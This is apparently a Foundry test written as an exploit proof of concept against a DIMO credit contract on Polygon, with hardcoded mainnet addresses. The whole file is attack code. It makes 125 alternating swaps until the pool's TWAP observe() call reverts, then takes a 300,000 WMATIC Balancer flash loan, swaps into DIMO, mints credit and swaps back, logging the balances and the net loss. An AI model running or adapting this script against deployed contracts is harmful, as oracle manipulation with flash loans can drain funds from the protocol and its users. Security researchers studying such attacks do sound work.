// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
import "forge-std/console.sol";
interface IERC20 { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); }
interface IWMATIC is IERC20 { function deposit() external payable; }
interface IUniV3Pool { function swap(address recipient,bool zeroForOne,int256 amountSpecified,uint160 sqrtPriceLimitX96,bytes calldata data) external returns(int256,int256); function observe(uint32[] calldata) external view returns(int56[] memory,uint160[] memory); }
interface ITwapV3 { function getAmountUsdPerToken() external returns(uint256,uint256); }
interface IDimoCredit { function mint(address,uint256,bytes calldata) external; function receiver() external view returns(address); }
interface IBalancerVault { function flashLoan(address recipient,address[] memory tokens,uint256[] memory amounts,bytes memory userData) external; }
contract FullFlashDimoTest is Test {
 IUniV3Pool constant POOL = IUniV3Pool(0x41e64a5Bc929fA8E6a9C8d7E3b81A13b21Ff3045);
 IWMATIC constant WMATIC = IWMATIC(0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270);
 IERC20 constant DIMO = IERC20(0xE261D618a959aFfFd53168Cd07D12E37B26761db);
 ITwapV3 constant TWAP = ITwapV3(0x9F69397e4DA560A5189d8cEC1f2c0B6354d48c01);
 IDimoCredit constant DCX = IDimoCredit(0x7186F9aC35d24c9a4cf1E58a797c04DF1b334322);
 IBalancerVault constant VAULT = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
 uint160 constant MIN_SQRT=4295128740; uint160 constant MAX_SQRT=1461446703485210103287273052203988822378723970341;
 uint256 totalDeposited; uint256 paidOut;
 receive() external payable {}
 function uniswapV3SwapCallback(int256 a0,int256 a1,bytes calldata) external { require(msg.sender==address(POOL)); if(a0>0) WMATIC.transfer(msg.sender,uint256(a0)); if(a1>0) DIMO.transfer(msg.sender,uint256(a1)); }
 function _swap(bool z,int256 amt) internal returns(int256,int256){ uint160 lim=z?MIN_SQRT+1:MAX_SQRT-1; return POOL.swap(address(this),z,amt,lim,""); }
 function _deposit(uint256 w) internal { WMATIC.deposit{value: w}(); totalDeposited+=w; }
 function receiveFlashLoan(address[] memory,uint256[] memory amounts,uint256[] memory feeAmounts,bytes memory) external {
   require(msg.sender==address(VAULT));
   uint256 w0=WMATIC.balanceOf(address(this));
   _swap(true,int256(amounts[0]));
   DIMO.approve(address(DCX),type(uint256).max);
   DCX.mint(address(this),1_000_000 ether,"");
   _swap(false,int256(DIMO.balanceOf(address(this))));
   console.log("callback flash amount",amounts[0]); console.log("callback fee",feeAmounts[0]);
   console.log("callback WMATIC delta",int256(WMATIC.balanceOf(address(this)))-int256(w0));
   WMATIC.transfer(address(VAULT), amounts[0]+feeAmounts[0]);
 }
 function test_full_rotation_balancer_flashloan() public {
   vm.deal(address(this),1_000_000 ether);
   _deposit(2000 ether);
   _swap(true,int256(1000 ether));
   for(uint i=0;i<125;i++){ vm.roll(block.number+1); vm.warp(block.timestamp+2); if(i%2==0){_swap(false,int256(80 ether));} else {_swap(true,int256(15 ether));} }
   uint32[] memory secs=new uint32[](2); secs[0]=1800; secs[1]=0;
   bool rev; try POOL.observe(secs){} catch { rev=true; }
   require(rev,"observe not reverted");
   console.log("preflash WMATIC",WMATIC.balanceOf(address(this)));
   console.log("preflash DIMO",DIMO.balanceOf(address(this)));
   // top up own working capital for repayment shortfall (needs ~1900 WMATIC beyond rotation leftover)
   _deposit(2000 ether);
   address[] memory toks=new address[](1); toks[0]=address(WMATIC);
   uint256[] memory amts=new uint256[](1); amts[0]=300_000 ether;
   VAULT.flashLoan(address(this),toks,amts,"");
   console.log("postflash WMATIC",WMATIC.balanceOf(address(this)));
   console.log("postflash DIMO",DIMO.balanceOf(address(this)));
   console.log("totalDeposited WMATIC",totalDeposited);
   console.log("net WMATIC loss",totalDeposited - WMATIC.balanceOf(address(this)));
 }
}
